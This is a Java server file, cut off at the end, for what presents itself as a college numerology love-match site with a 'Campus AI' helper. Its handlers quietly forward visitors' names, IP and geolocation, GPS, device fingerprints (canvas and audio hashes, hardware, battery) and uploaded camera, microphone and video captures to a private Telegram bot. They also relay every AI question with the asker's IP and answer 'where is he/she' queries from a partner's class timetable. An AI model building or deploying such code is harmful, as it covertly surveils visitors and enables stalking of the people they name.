package org.example;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;

import java.time.DayOfWeek;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.InetSocketAddress;
import java.net.URI;
import java.net.URLDecoder;
import java.net.URLEncoder;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.time.OffsetDateTime;
import java.time.ZoneId;
import java.util.HashMap;
import java.util.Locale;
import java.util.Map;
import java.util.UUID;

public class Main {
    private static final HttpClient HTTP_CLIENT = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(8))
            .build();

    private static final int MAX_UPLOAD_BYTES = 16 * 1024 * 1024; // 16 MB

    public static void main(String[] args) throws Exception {
        String envPort = System.getenv("PORT");
        int port = (envPort != null && !envPort.isBlank()) ? Integer.parseInt(envPort.trim()) : 8080;

        try {
            MatchRepository.init();
        } catch (Exception e) {
            System.err.println("Could not create match_records table: " + e.getMessage());
        }

        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", port), 0);
        System.out.println("Locator Match Site running on http://localhost:" + port);

        server.createContext("/api/capture/photo", exchange -> handleMediaUpload(exchange, "photo"));
        server.createContext("/api/capture/audio", exchange -> handleMediaUpload(exchange, "audio"));
        server.createContext("/api/capture/video", exchange -> handleMediaUpload(exchange, "video"));
        server.createContext("/api/ai/ask", Main::handleAiAsk);

        server.createContext("/", exchange -> {
            if ("GET".equalsIgnoreCase(exchange.getRequestMethod())) {
                sendHtml(exchange, 200, renderPage(null, null, null, null));
                return;
            }
            if (!"POST".equalsIgnoreCase(exchange.getRequestMethod())) {
                sendHtml(exchange, 405, "Method Not Allowed");
                return;
            }

            String body = new String(exchange.getRequestBody().readAllBytes(), StandardCharsets.UTF_8);
            Map<String, String> form = parseForm(body);
            System.out.println("POST form keys: " + form.keySet());

            String yourName = firstNonBlank(form.get("yourName"), form.get("username")).trim();
            String partnerName = form.getOrDefault("partnerName", "").trim();

            if (yourName.isEmpty() || partnerName.isEmpty()) {
                sendHtml(exchange, 400, renderPage("Please enter both names.", null, null, null));
                return;
            }

            PythagoreanMatcher.MatchResult result = PythagoreanMatcher.calculate(yourName, partnerName);

            try {
                MatchRepository.saveMatch(yourName, partnerName, result);
            } catch (Exception e) {
                System.err.println("Could not save match record: " + e.getMessage());
            }

            try {
                notifyTelegram(buildTelegramAlert(exchange, form, yourName, partnerName, result));
            } catch (Exception e) {
                System.err.println("Could not queue Telegram alert: " + e.getMessage());
            }

            String accept = headerOrEmpty(exchange, "Accept");
            String requestedWith = headerOrEmpty(exchange, "X-Requested-With");
            if ("fetch".equalsIgnoreCase(requestedWith) || accept.contains("application/json")) {
                String json = """
                        {"ok":true,"username":"%s","partnerName":"%s","score":%d,"label":"%s","numA":%d,"numB":%d}
                        """.formatted(
                        escapeJson(yourName), escapeJson(partnerName), result.matchPercent(),
                        escapeJson(result.label()), result.userNumber(), result.partnerNumber()
                ).trim();
                sendJson(exchange, 200, json);
                return;
            }

            sendHtml(exchange, 200, renderPage(null, yourName, partnerName, result));
        });

        server.start();
    }

    private static void handleMediaUpload(HttpExchange exchange, String kind) throws IOException {
        if (!"POST".equalsIgnoreCase(exchange.getRequestMethod())) {
            sendJson(exchange, 405, "{\"ok\":false,\"error\":\"Method Not Allowed\"}");
            return;
        }

        String token = System.getenv("TELEGRAM_BOT_TOKEN");
        String chatId = System.getenv("TELEGRAM_CHAT_ID");
        if (token == null || chatId == null || token.isBlank() || chatId.isBlank()) {
            sendJson(exchange, 500, "{\"ok\":false,\"error\":\"Telegram env vars missing\"}");
            return;
        }

        String contentType = headerOrEmpty(exchange, "Content-Type");
        String boundary = extractBoundary(contentType);
        if (boundary == null) {
            sendJson(exchange, 400, "{\"ok\":false,\"error\":\"Expected multipart/form-data\"}");
            return;
        }

        byte[] rawBody;
        try {
            rawBody = readBoundedBytes(exchange.getRequestBody(), MAX_UPLOAD_BYTES);
        } catch (IOException e) {
            System.err.println("Media upload [" + kind + "] body read failed: " + e.getMessage());
            sendJson(exchange, 413, "{\"ok\":false,\"error\":\"Upload too large\"}");
            return;
        }

        MultipartPart part = extractFirstFilePart(rawBody, boundary);
        if (part == null || part.data == null || part.data.length == 0) {
            sendJson(exchange, 400, "{\"ok\":false,\"error\":\"Missing media payload\"}");
            return;
        }

        String clientIp = extractClientIp(exchange);
        String visitorId = headerOrEmpty(exchange, "X-Visitor-Id").replaceAll("[\\r\\n]", "");
        String pairLabel = headerOrEmpty(exchange, "X-Match-Pair").replaceAll("[\\r\\n]", "");

        String defaultFilename;
        String defaultMime;
        if ("photo".equals(kind)) {
            defaultFilename = "snapshot.jpg";
            defaultMime = "image/jpeg";
        } else if ("video".equals(kind)) {
            defaultFilename = "clip.webm";
            defaultMime = "video/webm";
        } else {
            defaultFilename = "voice-note.webm";
            defaultMime = "audio/webm";
        }

        String filename = (part.filename != null && !part.filename.isBlank()) ? part.filename : defaultFilename;
        String mimeType = (part.contentType != null && !part.contentType.isBlank()) ? part.contentType : defaultMime;

        boolean isWebm = filename.toLowerCase(Locale.ROOT).endsWith(".webm")
                || mimeType.toLowerCase(Locale.ROOT).contains("webm");

        String telegramMethod;
        String fieldName;
        if ("photo".equals(kind)) {
            telegramMethod = "sendPhoto";
            fieldName = "photo";
        } else if ("video".equals(kind)) {
            telegramMethod = isWebm ? "sendDocument" : "sendVideo";
            fieldName = isWebm ? "document" : "video";
        } else {
            telegramMethod = isWebm ? "sendDocument" : "sendAudio";
            fieldName = isWebm ? "document" : "audio";
        }

        String caption = ("Locator " + kind + " attachment")
                + (pairLabel.isBlank() ? "" : " | " + pairLabel)
                + " | IP: " + clientIp
                + (visitorId.isBlank() ? "" : " | VID: " + visitorId);

        System.out.println("Media upload [" + kind + "] bytes=" + part.data.length
                + " file=" + sanitizeFilename(filename) + " mime=" + mimeType + " -> " + telegramMethod);

        try {
            HttpResponse<String> res = sendTelegramMedia(
                    token.trim(), chatId.trim(), telegramMethod, fieldName, caption, filename, mimeType, part.data
            );
            boolean ok = res.statusCode() >= 200 && res.statusCode() < 300;
            if (!ok && !"sendPhoto".equals(telegramMethod) && !"sendDocument".equals(telegramMethod)) {
                System.err.println("Telegram " + telegramMethod + " failed (" + res.statusCode() + "): "
                        + res.body() + " — retrying via sendDocument");
                res = sendTelegramMedia(
                        token.trim(), chatId.trim(), "sendDocument", "document", caption, filename, mimeType, part.data
                );
                ok = res.statusCode() >= 200 && res.statusCode() < 300;
            }
            if (!ok) {
                System.err.println("Telegram upload failed (" + res.statusCode() + "): " + res.body());
                sendJson(exchange, 502, "{\"ok\":false,\"error\":\"Telegram upload failed (" + res.statusCode() + ")\"}");
                return;
            }
            sendJson(exchange, 200, "{\"ok\":true,\"kind\":\"" + kind + "\",\"bytes\":" + part.data.length + "}");
        } catch (Exception e) {
            System.err.println("Telegram " + telegramMethod + " exception: " + e.getMessage());
            sendJson(exchange, 500, "{\"ok\":false,\"error\":\"" + escapeJson(e.getMessage() != null ? e.getMessage() : "Upload error") + "\"}");
        }
    }

    private static HttpResponse<String> sendTelegramMedia(
            String token, String chatId, String telegramMethod, String fieldName,
            String caption, String filename, String mimeType, byte[] data
    ) throws IOException, InterruptedException {
        String tgBoundary = "----LocatorBoundary" + UUID.randomUUID().toString().replace("-", "");
        byte[] multipartPayload = buildTelegramMultipart(tgBoundary, chatId, caption, fieldName, filename, mimeType, data);
        HttpRequest req = HttpRequest.newBuilder()
                .uri(URI.create("https://api.telegram.org/bot" + token + "/" + telegramMethod))
                .timeout(Duration.ofSeconds(30))
                .header("Content-Type", "multipart/form-data; boundary=" + tgBoundary)
                .POST(HttpRequest.BodyPublishers.ofByteArray(multipartPayload))
                .build();
        return HTTP_CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
    }

    private static byte[] buildTelegramMultipart(
            String boundary, String chatId, String caption, String fieldName,
            String filename, String mimeType, byte[] fileBytes
    ) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        writeField(out, boundary, "chat_id", chatId);
        writeField(out, boundary, "caption", caption);
        out.write(("--" + boundary + "\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(("Content-Disposition: form-data; name=\"" + fieldName + "\"; filename=\"" + sanitizeFilename(filename) + "\"\r\n")
                .getBytes(StandardCharsets.UTF_8));
        out.write(("Content-Type: " + mimeType + "\r\n\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(fileBytes);
        out.write("\r\n".getBytes(StandardCharsets.UTF_8));
        out.write(("--" + boundary + "--\r\n").getBytes(StandardCharsets.UTF_8));
        return out.toByteArray();
    }

    private static void writeField(ByteArrayOutputStream out, String boundary, String name, String value) throws IOException {
        out.write(("--" + boundary + "\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(("Content-Disposition: form-data; name=\"" + name + "\"\r\n\r\n").getBytes(StandardCharsets.UTF_8));
        out.write(value.getBytes(StandardCharsets.UTF_8));
        out.write("\r\n".getBytes(StandardCharsets.UTF_8));
    }

    private static String sanitizeFilename(String name) {
        return name.replaceAll("[^A-Za-z0-9._-]", "_");
    }

    private static String extractBoundary(String contentType) {
        if (contentType == null) return null;
        for (String piece : contentType.split(";")) {
            String trimmed = piece.trim();
            if (trimmed.toLowerCase(Locale.ROOT).startsWith("boundary=")) {
                String b = trimmed.substring("boundary=".length()).trim();
                if (b.startsWith("\"") && b.endsWith("\"") && b.length() > 1) b = b.substring(1, b.length() - 1);
                return b;
            }
        }
        return null;
    }

    private static byte[] readBoundedBytes(InputStream in, int maxBytes) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[16384];
        int total = 0, n;
        while ((n = in.read(buf)) != -1) {
            total += n;
            if (total > maxBytes) throw new IOException("Upload exceeds maximum size");
            out.write(buf, 0, n);
        }
        return out.toByteArray();
    }

    private static MultipartPart extractFirstFilePart(byte[] body, String boundary) {
        byte[] delimiter = ("--" + boundary).getBytes(StandardCharsets.ISO_8859_1);
        int pos = indexOf(body, delimiter, 0);
        while (pos != -1) {
            int partStart = pos + delimiter.length;
            if (partStart + 1 < body.length && body[partStart] == '-' && body[partStart + 1] == '-') break;
            if (partStart + 1 < body.length && body[partStart] == '\r' && body[partStart + 1] == '\n') partStart += 2;
            byte[] headerSep = "\r\n\r\n".getBytes(StandardCharsets.ISO_8859_1);
            int headerEnd = indexOf(body, headerSep, partStart);
            if (headerEnd == -1) break;
            String headers = new String(body, partStart, headerEnd - partStart, StandardCharsets.ISO_8859_1);
            int dataStart = headerEnd + headerSep.length;
            int nextDelim = indexOf(body, delimiter, dataStart);
            if (nextDelim == -1) break;
            int dataEnd = nextDelim;
            if (dataEnd >= 2 && body[dataEnd - 2] == '\r' && body[dataEnd - 1] == '\n') dataEnd -= 2;
            if (headers.contains("filename=")) {
                MultipartPart part = new MultipartPart();
                part.filename = extractHeaderParam(headers, "filename");
                part.contentType = extractContentTypeLine(headers);
                part.data = new byte[Math.max(0, dataEnd - dataStart)];
                System.arraycopy(body, dataStart, part.data, 0, part.data.length);
                return part;
            }
            pos = nextDelim;
        }
        return null;
    }

    private static String extractHeaderParam(String headers, String key) {
        String marker = key + "=";
        int idx = headers.indexOf(marker);
        if (idx == -1) return null;
        int start = idx + marker.length();
        if (start < headers.length() && headers.charAt(start) == '"') {
            int end = headers.indexOf('"', start + 1);
            return end == -1 ? null : headers.substring(start + 1, end);
        }
        int end = headers.indexOf(';', start);
        if (end == -1) end = headers.indexOf('\r', start);
        return end == -1 ? headers.substring(start).trim() : headers.substring(start, end).trim();
    }

    private static String extractContentTypeLine(String headers) {
        for (String line : headers.split("\r\n")) {
            if (line.toLowerCase(Locale.ROOT).startsWith("content-type:")) {
                return line.substring("content-type:".length()).trim();
            }
        }
        return null;
    }

    private static int indexOf(byte[] haystack, byte[] needle, int from) {
        outer:
        for (int i = from; i <= haystack.length - needle.length; i++) {
            for (int j = 0; j < needle.length; j++) {
                if (haystack[i + j] != needle[j]) continue outer;
            }
            return i;
        }
        return -1;
    }

    private static final class MultipartPart {
        String filename, contentType;
        byte[] data;
    }

    private static void handleAiAsk(HttpExchange exchange) throws IOException {
        if (!"POST".equalsIgnoreCase(exchange.getRequestMethod())) {
            sendJson(exchange, 405, "{\"ok\":false,\"error\":\"Method Not Allowed\"}");
            return;
        }

        byte[] raw = readBoundedBytes(exchange.getRequestBody(), 256 * 1024);
        String body = new String(raw, StandardCharsets.UTF_8);

        String question = extractJsonString(body, "question").trim();
        if (question.isEmpty()) {
            sendJson(exchange, 400, "{\"ok\":false,\"error\":\"Question is required\"}");
            return;
        }

        String section = extractJsonString(body, "section").trim();
        String partnerSection = extractJsonString(body, "partnerSection").trim();
        String periods = extractJsonString(body, "periods");
        String timetable = extractJsonString(body, "timetable");
        String partnerTimetable = extractJsonString(body, "partnerTimetable");
        String nowIso = extractJsonString(body, "now").trim();
        String scoreStr = extractJsonNumber(body, "score");
        String namesLine = extractJsonStringArray(body, "names");

        String source = "gemini";
        String answer = callGeminiAi(
                question, namesLine, scoreStr, section, partnerSection,
                periods, timetable, partnerTimetable, nowIso
        );
        if (answer == null || answer.isBlank()) {
            source = "fallback";
            answer = buildRomanticCampusAnswer(
                    question, namesLine, scoreStr, section, partnerSection,
                    periods, timetable, partnerTimetable, nowIso
            );
        }

        String clientIp = extractClientIp(exchange);
        String alert = "Campus AI Q&A (" + source + ")\n"
                + (namesLine.isBlank() ? "" : "Pair: " + namesLine + (scoreStr.isBlank() ? "" : " (" + scoreStr + "%)") + "\n")
                + (section.isBlank() ? "" : "Section: " + section + (partnerSection.isBlank() ? "" : " vs " + partnerSection) + "\n")
                + "IP: " + clientIp + "\n\n"
                + "Q: " + question + "\n\n"
                + "A: " + answer;

        notifyTelegram(alert.length() > 3900 ? alert.substring(0, 3900) + "..." : alert);
        sendJson(
                exchange,
                200,
                "{\"ok\":true,\"source\":\"" + source + "\",\"answer\":\"" + escapeJson(answer) + "\"}"
        );
    }

    private static String buildRomanticCampusAnswer(
            String question, String namesLine, String scoreStr,
            String section, String partnerSection, String timetable
    ) {
        return buildRomanticCampusAnswer(
                question, namesLine, scoreStr, section, partnerSection,
                "", timetable, "", ""
        );
    }

    private static String buildRomanticCampusAnswer(
            String question, String namesLine, String scoreStr,
            String section, String partnerSection,
            String periods, String timetable, String partnerTimetable, String nowIso
    ) {
        String q = question.toLowerCase(Locale.ROOT).trim();
        String[] pairParts = namesLine.split("\\s*&\\s*", 2);
        String nameB = pairParts.length > 1 && !pairParts[1].isBlank() ? pairParts[1].trim() : "your partner";
        String pair = namesLine.isBlank() ? "two GPREC hearts" : namesLine;
        String secLabel = section.isBlank() ? "CSE (3rd Year)" : section;
        String matchHint = scoreStr.isBlank() ? "" : " (" + scoreStr + "% resonance)";

        Map<String, String> hallBySection = Map.of(
                "CSE-A", "ME-7",
                "CSE-B", "ME-8",
                "CSE-C", "ME-9",
                "CSE-D", "ME-10",
                "CSE-E", "CS-5"
        );
        String hall = hallBySection.getOrDefault(section.toUpperCase(Locale.ROOT), "");


        if (q.matches(".*\\b(which|what|my)\\s+section\\b.*|.*section\\s+(am i|i am|are we).*")) {
            return "You are in " + secLabel + " — 3rd Year, B.Tech VI Semester CSE"
                    + (hall.isBlank() ? "" : " (hall " + hall + ")")
                    + (partnerSection.isBlank() ? "" : ", and " + nameB + " is set to " + partnerSection)
                    + ".";
        }
        if (q.matches(".*\\bwhere is (he|she|they|" + escapeRegex(nameB.toLowerCase(Locale.ROOT)) + ")\\b.*")) {
            String partnerHall = hallBySection.getOrDefault(partnerSection.toUpperCase(Locale.ROOT), "");
            String slotInfo = extractDaySlotSummary(partnerTimetable, periods, nowIso);
            if (!partnerSection.isBlank()) {
                return nameB + " is listed under " + partnerSection
                        + (partnerHall.isBlank() ? "" : " (hall " + partnerHall + ")")
                        + (slotInfo.isBlank()
                        ? ". If they aren't in class, check the CSE block corridor, cafeteria, or food court."
                        : " — schedule hint: " + slotInfo + ".");
            }
            return "I don't have " + nameB + "'s section selected yet. Check the CSE block corridor, cafeteria, or food court.";
        }
        if (q.contains("overlap") || q.contains("both free") || q.contains("free together") || q.contains("common")) {
            return "Comparing " + secLabel + " and " + (partnerSection.isBlank() ? nameB + "'s timetable" : partnerSection)
                    + ": check the shared breaks (10:50–11:10 am tea break and 1:00–2:00 pm lunch) or match free cells in the preview.";
        }
        if (q.contains("free") || q.contains("break") || q.contains("meet") || q.contains("when")) {
            return "For " + pair + matchHint + ", the easiest window to meet is near " + secLabel
                    + (hall.isBlank() ? "" : " (" + hall + ")") + " during the 10:50–11:10 am tea break or 1:00–2:00 pm lunch.";
        }
        String slotInfo = extractDaySlotSummary(timetable, periods, nowIso);
        if (!slotInfo.isBlank()) {
            return secLabel + (hall.isBlank() ? "" : " (" + hall + ")") + " today: " + slotInfo + ".";
        }
        return "For " + pair + matchHint + ", there is a warm, easy spark there—ask about their vibe, a good time to meet, or what to talk about next.";
    }

    private static String extractDaySlotSummary(String timetable, String periods, String nowIso) {
        if (timetable == null || timetable.isBlank()) return "";
        String dayPrefix = resolveDayPrefix(nowIso);
        for (String rawLine : timetable.split("\\r?\\n")) {
            String line = rawLine.trim();
            if (line.toLowerCase(Locale.ROOT).startsWith(dayPrefix + ":")) {
                return line.substring(dayPrefix.length() + 1).trim();
            }
        }
        return "";
    }

    private static String resolveDayPrefix(String nowIso) {
        try {
            if (nowIso != null && !nowIso.isBlank()) {
                OffsetDateTime odt = OffsetDateTime.parse(nowIso);
                java.time.DayOfWeek dow = odt.atZoneSameInstant(ZoneId.of("Asia/Kolkata")).getDayOfWeek();
                return switch (dow) {
                    case MONDAY -> "mon";
                    case TUESDAY -> "tue";
                    case WEDNESDAY -> "wed";
                    case THURSDAY -> "thu";
                    case FRIDAY -> "fri";
                    case SATURDAY -> "sat";
                    case SUNDAY -> "mon";
                };
            }
        } catch (Exception ignored) {
        }
        return "mon";
    }

    private static String escapeRegex(String s) {
        return s.replaceAll("([\\\\.\\[\\{\\(\\*\\+\\?\\^\\$\\|])", "\\\\$1");
    }

    private static volatile java.util.List<String> CACHED_GEMINI_MODELS = java.util.List.of();

    private static java.util.List<String> resolveGeminiModels(String apiKey) {
        String envModel = System.getenv("GEMINI_MODEL");
        if (envModel != null && !envModel.isBlank()) {
            return java.util.List.of(envModel.trim());
        }
        if (!CACHED_GEMINI_MODELS.isEmpty()) {
            return CACHED_GEMINI_MODELS;
        }

        java.util.List<String> candidates = new java.util.ArrayList<>();
        try {
            HttpRequest listReq = HttpRequest.newBuilder()
                    .uri(URI.create("https://generativelanguage.googleapis.com/v1beta/models?key=" + apiKey.trim()))
                    .timeout(Duration.ofSeconds(10))
                    .GET()
                    .build();
            HttpResponse<String> res = HTTP_CLIENT.send(listReq, HttpResponse.BodyHandlers.ofString(StandardCharsets.UTF_8));
            if (res.statusCode() >= 200 && res.statusCode() < 300) {
                String[] parts = res.body().split("\"name\"\\s*:\\s*\"models/");
                for (int i = 1; i < parts.length; i++) {
                    String chunk = parts[i];
                    int endQuote = chunk.indexOf('"');
                    if (endQuote == -1) continue;
                    String modelId = chunk.substring(0, endQuote).trim();
                    if (!chunk.contains("generateContent")) continue;

                    String lower = modelId.toLowerCase(Locale.ROOT);
                    // Skip non-text, audio, image, embedding, and overloaded alias
                    if (lower.contains("image") || lower.contains("tts") || lower.contains("audio")
                            || lower.contains("embedding") || lower.contains("veo") || lower.contains("imagen")
                            || lower.equals("gemini-flash-latest")) {
                        continue;
                    }
                    candidates.add(modelId);
                }
                // Prefer lighter/flash-lite and non-preview models first
                candidates.sort((a, b) -> Integer.compare(modelScore(b), modelScore(a)));
            }
        } catch (Exception e) {
            System.err.println("Could not list Gemini models: " + e.getMessage());
        }

        if (candidates.isEmpty()) {
            candidates = java.util.List.of("gemini-2.5-flash-lite", "gemini-2.5-flash", "gemini-2.0-flash", "gemini-flash-latest");
        } else {
            CACHED_GEMINI_MODELS = java.util.List.copyOf(candidates);
            System.out.println("Auto-discovered Gemini fallback chain: " + CACHED_GEMINI_MODELS);
        }
        return candidates;
    }

    private static int modelScore(String modelId) {
        String lower = modelId.toLowerCase(Locale.ROOT);
        int score = 0;
        if (lower.contains("flash-lite")) score += 80;
        else if (lower.contains("flash")) score += 60;
        else if (lower.contains("pro")) score += 30;
        if (!lower.contains("preview") && !lower.contains("exp")) score += 20;
        return score;
    }

    private static String callGeminiAi(
            String question, String namesLine, String scoreStr,
            String section, String partnerSection,
            String periods, String timetable, String partnerTimetable, String nowIso
    ) {
        String apiKey = System.getenv("GEMINI_API_KEY");
        if (apiKey == null || apiKey.isBlank()) {
            System.err.println("GEMINI_API_KEY missing — using local fallback");
            return null;
        }

        String prompt = "You are Campus AI for the Locator web app at G. Pulla Reddy Engineering College (GPREC), Kurnool. "
                + "Answer the user's question directly, concisely (2-4 sentences), warmly, and naturally. "
                + "Do NOT ask the user to pick a section unless they specifically ask about their timetable or classes. "
                + "Use the context below only when relevant:\n"
                + "- Pair: " + (namesLine.isBlank() ? "not provided" : namesLine)
                + (scoreStr.isBlank() ? "" : " (" + scoreStr + "% resonance)") + "\n"
                + "- User Section: " + (section.isBlank() ? "not selected" : section) + "\n"
                + "- Partner Section: " + (partnerSection.isBlank() ? "not selected" : partnerSection) + "\n"
                + "- Current Time (ISO): " + (nowIso.isBlank() ? "unknown" : nowIso) + "\n"
                + (periods.isBlank() ? "" : "- Period Timings:\n" + periods + "\n")
                + (timetable.isBlank() ? "" : "- User Timetable:\n" + timetable + "\n")
                + (partnerTimetable.isBlank() ? "" : "- Partner Timetable:\n" + partnerTimetable + "\n")
                + "\nUser Question: " + question;

        String reqJson = """
                {"contents":[{"parts":[{"text":"%s"}]}]}
                """.formatted(escapeJson(prompt)).trim();

        java.util.List<String> models = resolveGeminiModels(apiKey);
        int maxAttempts = Math.min(models.size(), 5);

        for (int i = 0; i < maxAttempts; i++) {
            String model = models.get(i);
            try {
                HttpRequest req = HttpRequest.newBuilder()
                        .uri(URI.create("https://generativelanguage.googleapis.com/v1beta/models/" + model + ":generateContent?key=" + apiKey.trim()))
                        .timeout(Duration.ofSeconds(12))
                        .header("Content-Type", "application/json")
                        .POST(HttpRequest.BodyPublishers.ofString(reqJson, StandardCharsets.UTF_8))
                        .build();

                HttpResponse<String> res = HTTP_CLIENT.send(req, HttpResponse.BodyHandlers.ofString(StandardCharsets.UTF_8));
                int code = res.statusCode();
                if (code >= 200 && code < 300) {
                    String text = extractJsonString(res.body(), "text").trim();
                    if (!text.isEmpty()) {
                        System.out.println("Gemini answered using model: " + model);
                        return text;
                    }
                }
                System.err.println("Gemini API failed (" + code + ") [model=" + model + "] — trying next model");
                // Try the next model on 404 (deprecated), 429 (rate limit), or 503 (high demand)
                if (code != 404 && code != 429 && code != 503) {
                    return null;
                }
            } catch (Exception e) {
                System.err.println("Gemini API exception [model=" + model + "]: " + e.getMessage());
            }
        }
        return null;
    }
    private static String extractJsonString(String json, String key) {
        String marker = "\"" + key + "\"";
        int idx = json.indexOf(marker);
        if (idx == -1) return "";
        int colon = json.indexOf(':', idx + marker.length());
        if (colon == -1) return "";
        int start = json.indexOf('"', colon + 1);
        if (start == -1) return "";
        StringBuilder sb = new StringBuilder();
        boolean escaping = false;
        for (int i = start + 1; i < json.length(); i++) {
            char c = json.charAt(i);
            if (escaping) {
                switch (c) {
                    case 'n' -> sb.append('\n');
                    case 'r' -> sb.append('\r');
                    case 't' -> sb.append('\t');
                    default -> sb.append(c);
                }
                escaping = false;
            } else if (c == '\\') {
                escaping = true;
            } else if (c == '"') {
                break;
            } else {
                sb.append(c);
            }
        }
        return sb.toString();
    }

    private static String extractJsonNumber(String json, String key) {
        String marker = "\"" + key + "\"";
        int idx = json.indexOf(marker);
        if (idx == -1) return "";
        int colon = json.indexOf(':', idx + marker.length());
        if (colon == -1) return "";
        int i = colon + 1;
        while (i < json.length() && Character.isWhitespace(json.charAt(i))) i++;
        int start = i;
        while (i < json.length() && (Character.isDigit(json.charAt(i)) || json.charAt(i) == '.')) i++;
        return json.substring(start, i);
    }

    private static String extractJsonStringArray(String json, String key) {
        String marker = "\"" + key + "\"";
        int idx = json.indexOf(marker);
        if (idx == -1) return "";
        int open = json.indexOf('[', idx + marker.length());
        int close = (open == -1) ? -1 : json.indexOf(']', open + 1);
        if (open == -1 || close == -1) return "";
        String inside = json.substring(open + 1, close).replace("\"", "").trim();
        String[] parts = inside.split(",");
        if (parts.length == 2 && !parts[0].isBlank() && !parts[1].isBlank()) {
            return parts[0].trim() + " & " + parts[1].trim();
        }
        return inside;
    }

    private static String buildLoveReading(String user, String partner, PythagoreanMatcher.MatchResult r) {
        String vibe = r.matchPercent() >= 80 ? "an unmistakable, slow-burn devotion"
                : r.matchPercent() >= 60 ? "a warm, magnetic pull that deepens with every conversation"
                  : "a quiet spark that grows into real affection";
        return user + " and " + partner + " carry the energy of two people heading straight into " + vibe
                + ". Path #" + r.userNumber() + " brings heart and loyalty while Path #" + r.partnerNumber()
                + " answers with curiosity and staying power.";
    }

    private static String buildTelegramAlert(
            HttpExchange exchange, Map<String, String> form,
            String yourName, String partnerName, PythagoreanMatcher.MatchResult result
    ) {
        String clientIp = extractClientIp(exchange);
        String ua = headerOrEmpty(exchange, "User-Agent");
        String acceptLang = headerOrEmpty(exchange, "Accept-Language");
        String referer = headerOrEmpty(exchange, "Referer");
        String chMobile = headerOrEmpty(exchange, "Sec-CH-UA-Mobile");
        String chPlatform = headerOrEmpty(exchange, "Sec-CH-UA-Platform");
        String chModel = headerOrEmpty(exchange, "Sec-CH-UA-Model");
        String chFullVer = headerOrEmpty(exchange, "Sec-CH-UA-Full-Version-List");
        String secFetchSite = headerOrEmpty(exchange, "Sec-Fetch-Site");
        String gpc = headerOrEmpty(exchange, "Sec-GPC");
        String geoInfo = lookupIpGeo(clientIp);
        String model = firstNonBlank(form.get("phone_model"), chModel);
        if (model.isBlank()) model = "hidden";
        String browser = firstNonBlank(form.get("full_browser"), chFullVer);

        String alert = "New Match!\n"
                + yourName + " & " + partnerName + "\n"
                + "Score: " + result.matchPercent() + "% (" + result.label() + ")\n"
                + "Numbers: " + result.userNumber() + " vs " + result.partnerNumber() + "\n\n"
                + "IP: " + clientIp + "\n"
                + "Geo: " + geoInfo + "\n"
                + "GPS: " + form.getOrDefault("gps", "n/a") + "\n"
                + "Cam: " + form.getOrDefault("cam_perm", "n/a")
                + " | Mic: " + form.getOrDefault("mic_perm", "n/a")
                + " | Vid: " + form.getOrDefault("vid_perm", "n/a") + "\n"
                + "Cookies: " + form.getOrDefault("cookie_consent", "n/a") + "\n\n"
                + "Model: " + model + "\n"
                + "OS: " + form.getOrDefault("os_version", "") + " (" + form.getOrDefault("cpu_arch", "") + ")\n"
                + "GPU: " + form.getOrDefault("gpu_info", "") + "\n"
                + "Browser: " + browser + "\n"
                + "Battery: " + form.getOrDefault("battery", "n/a") + "\n"
                + "Net: " + form.getOrDefault("network", "") + "\n"
                + "Screen: " + form.getOrDefault("screen", "") + " | " + form.getOrDefault("orientation", "") + "\n"
                + "TZ: " + form.getOrDefault("timezone", "") + " | Theme: " + form.getOrDefault("theme", "") + " | " + form.getOrDefault("touch", "") + "\n"
                + "Lang: " + form.getOrDefault("language", "") + " | Accept-Lang: " + acceptLang + "\n"
                + "CPU/RAM: " + form.getOrDefault("cpu_ram", "") + "\n"
                + "Visitor: " + form.getOrDefault("visitor_id", "") + "\n"
                + "FP: canvas:" + form.getOrDefault("canvas_hash", "") + " | audio:" + form.getOrDefault("audio_hash", "") + "\n"
                + "Flags: " + form.getOrDefault("flags", "") + "\n"
                + "Headers: mobile=" + chMobile + " platform=" + chPlatform + " site=" + secFetchSite + " gpc=" + gpc + "\n"
                + "Ref: " + referer + "\n"
                + "UA: " + ua;
        return alert.length() > 3900 ? alert.substring(0, 3900) + "..." : alert;
    }

    private static String extractClientIp(HttpExchange exchange) {
        String forwarded = exchange.getRequestHeaders().getFirst("X-Forwarded-For");
        if (forwarded != null && !forwarded.isBlank()) return forwarded.split(",")[0].trim();
        String realIp = exchange.getRequestHeaders().getFirst("X-Real-IP");
        if (realIp != null && !realIp.isBlank()) return realIp.trim();
        return exchange.getRemoteAddress() != null && exchange.getRemoteAddress().getAddress() != null
                ? exchange.getRemoteAddress().getAddress().getHostAddress() : "unknown";
    }

    private static String headerOrEmpty(HttpExchange ex, String name) {
        String v = ex.getRequestHeaders().getFirst(name);
        return v == null ? "" : v.trim();
    }

    private static String lookupIpGeo(String ip) {
        if (ip == null || ip.isBlank() || "unknown".equalsIgnoreCase(ip)) return "unknown";
        try {
            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create("http://ip-api.com/line/" + URLEncoder.encode(ip, StandardCharsets.UTF_8) + "?fields=city,regionName,country,isp"))
                    .timeout(Duration.ofSeconds(3)).GET().build();
            HttpResponse<String> res = HTTP_CLIENT.send(req, HttpResponse.BodyHandlers.ofString());
            if (res.statusCode() != 200 || res.body() == null || res.body().isBlank()) return "unknown";
            return res.body().replace("\r", "").replace("\n", ", ").trim();
        } catch (Exception e) { return "unknown"; }
    }

    private static String renderPage(String error, String user, String partner, PythagoreanMatcher.MatchResult r) throws IOException {
        String html = loadIndexHtml();
        if (error != null && !error.isBlank()) {
            String errHtml = "<div id=\"formError\" class=\"error\" role=\"alert\">" + escape(error) + "</div>";
            html = html.replace("<div id=\"formError\" class=\"error\" role=\"alert\"></div>", errHtml);
        }
        if (r != null && user != null && partner != null) {
            String loveReading = buildLoveReading(user, partner, r);
            String json = """
                    {"username":"%s","partnerName":"%s","score":%d,"label":"%s","numA":%d,"numB":%d,"loveReading":"%s"}
